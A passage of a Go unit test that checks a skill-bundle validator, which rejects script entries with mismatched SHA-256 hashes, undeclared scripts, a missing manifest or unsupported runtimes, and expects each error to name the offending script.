				{"skill": "export-leads", "script": "scripts/summarize.py", "runtime": "python3", "sha256": "` + sha256Hex(summarizePy) + `"},
				{"skill": "export-leads", "script": "scripts/check_env.sh", "runtime": "bash", "sha256": "` + sha256Hex(checkSh) + `"}
			]
		},
		"routines": ["routines/weekly-pipeline.yaml"]
	}`)
	report, err := Validate(context.Background(), buildWithHugo(validHugo, nil), WithResolver(pubResolver))
	if err != nil {
		t.Fatalf("expected valid skillScripts bundle to pass, got: %v", err)
	}
	if len(report.SkillScripts) != 2 {
		t.Fatalf("SkillScripts len = %d, want 2", len(report.SkillScripts))
	}

	// 2. SHA-256 mismatch on scripts/summarize.py must reject naming the script.
	wrongSHA := strings.Repeat("a", 64)
	mismatchHugo := []byte(`{
		"hugo": "1",
		"permissions": {
			"skillScripts": [
				{"skill": "export-leads", "script": "scripts/summarize.py", "runtime": "python3", "sha256": "` + wrongSHA + `"},
				{"skill": "export-leads", "script": "scripts/check_env.sh", "runtime": "bash", "sha256": "` + sha256Hex(checkSh) + `"}
			]
		},
		"routines": ["routines/weekly-pipeline.yaml"]
	}`)
	_, err = Validate(context.Background(), buildWithHugo(mismatchHugo, nil), WithResolver(pubResolver))
	if !errors.Is(err, ErrInvalidSkillScript) {
		t.Fatalf("SHA mismatch error = %v, want ErrInvalidSkillScript", err)
	}
	if !strings.Contains(err.Error(), "skills/export-leads/scripts/summarize.py") {
		t.Fatalf("expected error to name mismatched script, got: %v", err)
	}

	// 3. Undeclared scripts/sneaky.py must reject naming the undeclared script.
	_, err = Validate(context.Background(), buildWithHugo(validHugo, []InputFile{
		{Path: "skills/export-leads/scripts/sneaky.py", Content: []byte("print('sneaky')\n"), Mode: 0o755},
	}), WithResolver(pubResolver))
	if !errors.Is(err, ErrInvalidSkillScript) {
		t.Fatalf("undeclared script error = %v, want ErrInvalidSkillScript", err)
	}
	if !strings.Contains(err.Error(), "skills/export-leads/scripts/sneaky.py") {
		t.Fatalf("expected error to name undeclared script, got: %v", err)
	}

	// 4. Undeclared script when hugo.json is completely absent must also reject naming the script.
	_, err = Validate(context.Background(), buildWithHugo(nil, nil), WithResolver(pubResolver))
	if !errors.Is(err, ErrInvalidSkillScript) {
		t.Fatalf("missing hugo.json with scripts error = %v, want ErrInvalidSkillScript", err)
	}
	if !strings.Contains(err.Error(), "skills/export-leads/scripts/summarize.py") {
		t.Fatalf("expected error to name undeclared script, got: %v", err)
	}

	// 5. Unsupported runtime in hugo.json permissions.skillScripts[] must reject naming the script.
	badRuntimeHugo := []byte(`{
		"hugo": "1",
		"permissions": {
			"skillScripts": [
				{"skill": "export-leads", "script": "scripts/summarize.py", "runtime": "ruby", "sha256": "` + sha256Hex(summarizePy) + `"},
				{"skill": "export-leads", "script": "scripts/check_env.sh", "runtime": "bash", "sha256": "` + sha256Hex(checkSh) + `"}
			]
		},
		"routines": ["routines/weekly-pipeline.yaml"]
	}`)
	_, err = Validate(context.Background(), buildWithHugo(badRuntimeHugo, nil), WithResolver(pubResolver))
	if !errors.Is(err, ErrInvalidSkillScript) {
		t.Fatalf("bad runtime error = %v, want ErrInvalidSkillScript", err)
	}
	if !strings.Contains(err.Error(), "skills/export-leads/scripts/summarize.py") {
		t.Fatalf("expected error to name script with bad runtime, got: %v", err)
	}
}
